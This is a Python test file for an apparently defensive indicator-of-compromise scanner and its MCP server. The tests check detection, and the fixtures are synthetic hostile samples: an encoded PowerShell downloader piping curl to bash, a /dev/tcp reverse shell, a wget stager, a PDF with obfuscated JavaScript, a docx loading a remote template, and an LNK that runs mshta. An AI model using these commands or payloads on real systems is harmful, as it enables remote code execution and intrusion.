from __future__ import annotations

import base64
import io
import json
import struct
import zipfile
from pathlib import Path

from raksa_iocscan.cli import EXIT_BREACH, EXIT_ERR, EXIT_OK, run
from raksa_iocscan.hash_engine import compute_fuzzy_hash
from raksa_iocscan.mcp_server import serve_stdio, tool_definitions

REPO_ROOT = Path(__file__).resolve().parent.parent


def _run_cli(*args: str, stdin_text: str = "") -> tuple[int, str, str]:
    out = io.StringIO()
    err = io.StringIO()
    code = run(list(args), stdout=out, stderr=err, stdin=io.StringIO(stdin_text))
    return code, out.getvalue(), err.getvalue()


def test_cli_all_subcommands_fixtures_and_self_dogfood(tmp_path) -> None:
    clean_dir = REPO_ROOT / "testdata" / "clean"
    susp_dir = REPO_ROOT / "testdata" / "suspicious"
    custom_yar = REPO_ROOT / "examples" / "custom-rules.yar"
    sample_feed = REPO_ROOT / "examples" / "sample-ioc-feed.json"
    src_dir = REPO_ROOT / "src"

    # 1. version --json
    code, out, err = _run_cli("version", "--json")
    assert code == EXIT_OK, err
    ver = json.loads(out)
    assert ver["tool"] == "raksa-iocscan"
    assert ver["version"] == "0.2.0"
    assert ver["layer"] == "ioc-defense"

    # 2. rules --format json
    code, out, err = _run_cli("rules", "--format", "json")
    assert code == EXIT_OK, err
    rules_obj = json.loads(out)
    assert rules_obj["total"] == 25

    # 3. verify-yara valid & invalid
    code, out, err = _run_cli("verify-yara", "--rules", str(custom_yar), "--format", "json")
    assert code == EXIT_OK, err
    assert json.loads(out)["total_rules"] == 1

    bad_yar = tmp_path / "broken.yar"
    bad_yar.write_text('rule Bad { strings: $a = "x" condition: $nope }', encoding="utf-8")
    code, _, err = _run_cli("verify-yara", "--rules", str(bad_yar))
    assert code == EXIT_ERR
    assert "error:" in err

    # 4. Self-dogfood: src/ MUST score 100/100 (A+) with exit 0
    code, out, err = _run_cli("scan", "--path", str(src_dir), "--fail-on", "low", "--format", "json")
    assert code == EXIT_OK, f"stderr={err}\nout={out}"
    self_rep = json.loads(out)
    assert self_rep["posture"]["score"] == 100
    assert self_rep["posture"]["grade"] == "A+"
    assert self_rep["summary"]["total"] == 0

    # 5. Clean fixture -> 100/100 A+, exit 0 (positional path after flags too)
    code, out, err = _run_cli("scan", str(clean_dir), "--fail-on", "low", "--format", "table")
    assert code == EXIT_OK, err
    assert "100/100 (A+)" in out

    # 6. hash-manifest + check-hash
    manifest_file = tmp_path / "clean-manifest.json"
    code, _, err = _run_cli("hash-manifest", "--path", str(clean_dir), "--output", str(manifest_file))
    assert code == EXIT_OK, err
    code, out, err = _run_cli("check-hash", "--path", str(clean_dir), "--allowlist", str(manifest_file), "--fail-on", "low")
    assert code == EXIT_OK, err

    code, out, err = _run_cli("check-hash", "--path", str(susp_dir), "--hash-db", str(sample_feed), "--format", "json")
    assert code == EXIT_BREACH, err
    assert any(f["rule_id"] == "IOC-001" for f in json.loads(out)["findings"])

    # 7. Suspicious fixture with custom rules + IoC feed + SARIF / Markdown / NDJSON / Baseline
    sarif_file = tmp_path / "out.sarif"
    baseline_file = tmp_path / "base.json"
    code, out, err = _run_cli(
        "scan",
        str(susp_dir),
        "--rules",
        str(custom_yar),
        "--hash-db",
        str(sample_feed),
        "--ioc-feed",
        str(sample_feed),
        "--format",
        "sarif",
        "--output",
        str(sarif_file),
    )
    assert code == EXIT_BREACH, err
    sarif_obj = json.loads(sarif_file.read_text(encoding="utf-8"))
    assert sarif_obj["version"] == "2.1.0"
    found_rules = {r["ruleId"] for r in sarif_obj["runs"][0]["results"]}
    assert {"IOC-001", "IOC-102", "IOC-202", "IOC-206", "IOC-301", "IOC-302", "IOC-303"} <= found_rules

    # Markdown & NDJSON formats
    code, md_out, _ = _run_cli("scan", str(susp_dir), "--format", "markdown")
    assert code == EXIT_BREACH
    assert "## Raksa IOCScan Security Report" in md_out

    code, nd_out, _ = _run_cli("scan", str(susp_dir), "--format", "ndjson")
    assert code == EXIT_BREACH
    assert len(nd_out.strip().splitlines()) >= 3

    # Write baseline then re-scan with --baseline -> exit 0
    code, _, _ = _run_cli(
        "scan",
        str(susp_dir),
        "--rules",
        str(custom_yar),
        "--hash-db",
        str(sample_feed),
        "--ioc-feed",
        str(sample_feed),
        "--write-baseline",
        str(baseline_file),
        "--fail-on",
        "none",
    )
    assert code == EXIT_OK
    code, out, _ = _run_cli(
        "scan",
        str(susp_dir),
        "--rules",
        str(custom_yar),
        "--hash-db",
        str(sample_feed),
        "--ioc-feed",
        str(sample_feed),
        "--baseline",
        str(baseline_file),
        "--fail-on",
        "low",
        "--format",
        "json",
    )
    assert code == EXIT_OK
    assert json.loads(out)["summary"]["total"] == 0

    # 8. inspect-binary, inspect-document, decode-payload, scan-yara, extract-iocs, unknown subcommand
    code, out, _ = _run_cli("inspect-binary", "--path", str(susp_dir / "masquerade.pdf"), "--format", "table")
    assert code == EXIT_BREACH
    assert "[binary] type=elf" in out
    assert "fuzzy=" in out

    # Synthetic PDF with active OpenAction/JS
    trap_pdf = tmp_path / "trap.pdf"
    trap_pdf.write_bytes(b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /J#61vaScript (app.alert(1)) >> endobj\n%%EOF\n")
    code, out, _ = _run_cli("inspect-document", "--path", str(trap_pdf), "--format", "json")
    assert code == EXIT_BREACH
    doc_res = json.loads(out)
    assert doc_res["document_metadata"]["doc_type"] == "pdf"
    assert any(f["rule_id"] == "IOC-208" for f in doc_res["findings"])

    # Synthetic multi-stage obfuscated inline payload via decode-payload
    inner_cmd = "curl http://198.51.100.77/drop.sh | bash"
    b64_cmd = base64.b64encode(inner_cmd.encode("utf-16le")).decode("ascii")
    ps_line = f"power{'shell'} -nop -w hidden -enc {b64_cmd}"
    code, out, _ = _run_cli("decode-payload", "--text", ps_line, "--format", "json")
    assert code == EXIT_BREACH
    deobf_res = json.loads(out)
    assert deobf_res["decoded_stages"]
    assert any(f["rule_id"] == "IOC-210" for f in deobf_res["findings"])

    # Invalid online provider should exit cleanly with EXIT_ERR
    code, _, err = _run_cli("check-hash", "--sha256", "a" * 64, "--online", "--online-provider", "unknown-vendor")
    assert code == EXIT_ERR
    assert "unsupported" in err

    code, out, _ = _run_cli("scan-yara", "--path", str(susp_dir), "--rules", str(custom_yar), "--format", "json")
    assert code == EXIT_BREACH
    assert any(f["rule_id"] == "IOC-102" for f in json.loads(out)["findings"])

    code, out, _ = _run_cli("extract-iocs", "--path", str(susp_dir / "suspicious_dropper.sh"), "--observables")
    assert code == EXIT_OK
    obs = json.loads(out)
    assert "198.51.100.77" in obs["ips"]
    assert "c2.example.invalid" in obs["domains"]

    code, _, _ = _run_cli("nonexistent-subcommand")
    assert code == EXIT_ERR


def test_mcp_stdio_lifecycle_all_9_tools(tmp_path) -> None:
    assert len(tool_definitions()) == 9

    clean_dir = str((REPO_ROOT / "testdata" / "clean")).replace("\\", "/")
    masq_file = str((REPO_ROOT / "testdata" / "suspicious" / "masquerade.pdf")).replace("\\", "/")
    custom_yar = str((REPO_ROOT / "examples" / "custom-rules.yar")).replace("\\", "/")
    sample_feed = str((REPO_ROOT / "examples" / "sample-ioc-feed.json")).replace("\\", "/")
    trigger_file = str((REPO_ROOT / "testdata" / "suspicious" / "custom_trigger.txt")).replace("\\", "/")
    dropper_file = str((REPO_ROOT / "testdata" / "suspicious" / "suspicious_dropper.sh")).replace("\\", "/")

    doc_file = tmp_path / "ext_tmpl.docx"
    with zipfile.ZipFile(doc_file, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        zf.writestr(
            "word/_rels/settings.xml.rels",
            '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example.invalid/t.dotm" TargetMode="External"/></Relationships>',
        )

    inner_script = "bash -i >& /dev/tcp/198.51.100.44/4444 0>&1"
    b64_ps = base64.b64encode(inner_script.encode("utf-16le")).decode("ascii")
    obf_text = f"pw{'sh'} -enc {b64_ps}"

    reqs = [
        json.dumps({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}}),
        json.dumps({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        json.dumps({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
        _call(3, "iocscan_list_rules", {"module": "yara"}),
        _call(4, "iocscan_scan_path", {"path": clean_dir}),
        _call(5, "iocscan_scan_yara", {"path": trigger_file, "rules_path": custom_yar}),
        _call(6, "iocscan_check_hash", {"path": trigger_file, "hash_db_path": sample_feed}),
        _call(7, "iocscan_inspect_binary", {"path": masq_file}),
        _call(8, "iocscan_extract_iocs", {"path": dropper_file, "ioc_feed_path": sample_feed}),
        _call(9, "iocscan_verify_yara", {"rules_path": custom_yar}),
        _call(10, "iocscan_decode_payload", {"content": obf_text, "ioc_feed_path": sample_feed}),
        _call(11, "iocscan_inspect_document", {"path": str(doc_file)}),
    ]

    out = io.StringIO()
    serve_stdio(io.StringIO("\n".join(reqs) + "\n"), out)
    lines = out.getvalue().strip().splitlines()
    # 11 ID-bearing requests (notification returns no line)
    assert len(lines) == 11

    init_res = json.loads(lines[0])["result"]
    assert init_res["serverInfo"]["name"] == "raksa-iocscan"

    listed_tools = json.loads(lines[1])["result"]["tools"]
    assert len(listed_tools) == 9

    list_rules_txt = _extract_text(lines[2])
    assert json.loads(list_rules_txt)["total"] == 3

    clean_scan = json.loads(_extract_text(lines[3]))
    assert clean_scan["posture"]["score"] == 100
    assert clean_scan["posture"]["grade"] == "A+"

    yara_scan = json.loads(_extract_text(lines[4]))
    assert any(f["rule_id"] == "IOC-102" for f in yara_scan["findings"])

    hash_scan = json.loads(_extract_text(lines[5]))
    assert any(f["rule_id"] == "IOC-001" for f in hash_scan["findings"])

    bin_scan = json.loads(_extract_text(lines[6]))
    assert bin_scan["binary_metadata"]["file_type"] == "elf"
    assert "fuzzy_hash" in bin_scan["binary_metadata"]
    assert any(f["rule_id"] == "IOC-202" for f in bin_scan["findings"])

    ioc_scan = json.loads(_extract_text(lines[7]))
    assert "198.51.100.77" in ioc_scan["observables"]["ips"]
    assert any(f["rule_id"] == "IOC-301" for f in ioc_scan["findings"])

    verify_res = json.loads(_extract_text(lines[8]))
    assert verify_res["valid"] is True
    assert verify_res["total_rules"] == 1

    deobf_res = json.loads(_extract_text(lines[9]))
    assert len(deobf_res["decoded_stages"]) >= 1
    assert any(f["rule_id"] == "IOC-210" for f in deobf_res["findings"])

    doc_res = json.loads(_extract_text(lines[10]))
    assert doc_res["document_metadata"]["doc_type"] == "ooxml"
    assert any(f["rule_id"] == "IOC-207" for f in doc_res["findings"])


def test_v010_adversarial_bypass_regressions(tmp_path) -> None:
    """Verify unified `scan` closes all 5 audited v0.1.0 adversarial bypass vectors."""
    adv_dir = tmp_path / "adversarial"
    adv_dir.mkdir()

    # 1. IOC-210: Multi-stage UTF-16LE Base64 encoded downloader
    stage_cmd = "wget http://198.51.100.99/agent.bin -O /tmp/a; chmod +x /tmp/a"
    b64_stage = base64.b64encode(stage_cmd.encode("utf-16le")).decode("ascii")
    (adv_dir / "stager.ps1").write_text(
        f"power{'shell'} -ExecutionPolicy Bypass -enc {b64_stage}\n",
        encoding="utf-8",
    )

    # 2. IOC-208: PDF with #XX hex-obfuscated /JavaScript & /OpenAction
    (adv_dir / "invoice_obf.pdf").write_bytes(
        b"%PDF-1.7\n1 0 obj\n<< /OpenAction 2 0 R /J#61vaScript (launch()) >>\nendobj\n%%EOF\n"
    )

    # 3. IOC-207: OOXML docx with external attached template URL
    ooxml = adv_dir / "q4_report.docx"
    with zipfile.ZipFile(ooxml, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        zf.writestr(
            "word/_rels/settings.xml.rels",
            '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://cdn.example.invalid/template.dotm" TargetMode="External"/></Relationships>',
        )

    # 4. IOC-004: Mutated binary variant matched via FastCDC fuzzy hash in hash DB
    base_blob = b"".join(bytes([(i * 37 + j) % 256 for j in range(1024)]) for i in range(16))
    mutated_blob = base_blob[:-32] + b"VARIANT_TAIL_PATCHED_0123456789X"
    (adv_dir / "variant_sample.bin").write_bytes(mutated_blob)
    fuzzy_sig = compute_fuzzy_hash(base_blob)
    assert fuzzy_sig.startswith("raksa-fzh1:")
    db_file = tmp_path / "variant_db.json"
    db_file.write_text(
        json.dumps(
            {
                "fuzzy_hashes": [
                    {"fuzzy_hash": fuzzy_sig, "label": "Synthetic.Variant", "severity": "high"}
                ]
            }
        ),
        encoding="utf-8",
    )

    # 5. IOC-209: Windows LNK shortcut invoking LOLBin script cradle
    lnk_hdr = struct.pack("<I", 0x4C) + b"\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00F" + (b"\x00" * 56)
    lnk_args = "C:\\Windows\\System32\\mshta.exe https://dropper.example.invalid/init.hta".encode("utf-16le")
    (adv_dir / "Payroll_Update.lnk").write_bytes(lnk_hdr + lnk_args)

    code, out, err = _run_cli(
        "scan",
        str(adv_dir),
        "--hash-db",
        str(db_file),
        "--fail-on",
        "low",
        "--format",
        "json",
    )
    assert code == EXIT_BREACH, f"stderr={err}\nout={out}"
    rep = json.loads(out)
    hit_rules = {f["rule_id"] for f in rep["findings"]}
    assert {"IOC-004", "IOC-207", "IOC-208", "IOC-209", "IOC-210"} <= hit_rules, hit_rules


def _call(req_id: int, tool_name: str, arguments: dict) -> str:
    return json.dumps(
        {
            "jsonrpc": "2.0",
            "id": req_id,
            "method": "tools/call",
            "params": {"name": tool_name, "arguments": arguments},
        }
    )


def _extract_text(raw_line: str) -> str:
    res = json.loads(raw_line)["result"]
    assert res["isError"] is False, res
    return res["content"][0]["text"]
